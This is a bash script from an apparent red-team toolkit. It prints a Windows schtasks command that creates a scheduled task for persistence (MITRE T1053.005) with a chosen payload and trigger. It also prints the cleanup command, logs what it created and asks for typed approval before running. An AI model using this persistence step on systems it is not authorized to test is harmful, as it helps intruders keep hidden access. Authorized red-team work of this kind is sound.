#!/usr/bin/env bash
# Script: Scheduled Task Persistence
# Role: persistence
# MITRE ATT&CK: T1053.005 - Scheduled Task
# Description: Create scheduled task for persistence (Windows)

set -euo pipefail

readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly PROJECT_ROOT="$(cd "$SCRIPT_DIR/../../.." && pwd)"
readonly ROLE="persistence"
readonly MITRE_TECHNIQUE="T1053.005"
readonly REQUIRES_APPROVAL=true

source "$PROJECT_ROOT/scripts/utils/logger.sh"

usage() {
    cat << EOF
Usage: $(basename "$0") [OPTIONS]

Description:
    Create scheduled task for persistence
    ⚠️  Must document for cleanup!

Options:
    -n, --name          Task name
    -c, --command       Command/payload path
    -t, --trigger       Trigger: logon|boot|daily

MITRE ATT&CK: $MITRE_TECHNIQUE
Detection: MEDIUM
EOF
}

execute() {
    log_critical "Creating persistence: Scheduled task '$NAME'"
    log_warn "Trigger: $TRIGGER, Command: $COMMAND"
    
    # Document for cleanup
    local cleanup_file="$HOME/redteam/persistence/cleanup.txt"
    mkdir -p "$(dirname "$cleanup_file")"
    echo "$(date) - Scheduled Task: $NAME - $COMMAND" >> "$cleanup_file"
    
    log_info "Commands to run on target:"
    echo "schtasks /create /tn \"$NAME\" /tr \"$COMMAND\" /sc $TRIGGER"
    
    log_warn "Cleanup command:"
    echo "schtasks /delete /tn \"$NAME\" /f"
    
    log_info "Documented in $cleanup_file"
}

main() {
    local NAME="" COMMAND="" TRIGGER="logon"
    
    while [[ $# -gt 0 ]]; do
        case $1 in
            -n|--name) NAME="$2"; shift 2 ;;
            -c|--command) COMMAND="$2"; shift 2 ;;
            -t|--trigger) TRIGGER="$2"; shift 2 ;;
            *) log_error "Unknown: $1"; exit 1 ;;
        esac
    done
    
    [ -z "$NAME" ] && { log_error "Name required"; exit 1; }
    [ -z "$COMMAND" ] && { log_error "Command required"; exit 1; }
    
    log_critical "⚠️  PERSISTENCE - Approval required"
    read -p "Approved? (yes/no): " -r
    [[ ! $REPLY =~ ^[Yy]es$ ]] && exit 1
    
    execute
}

main "$@"
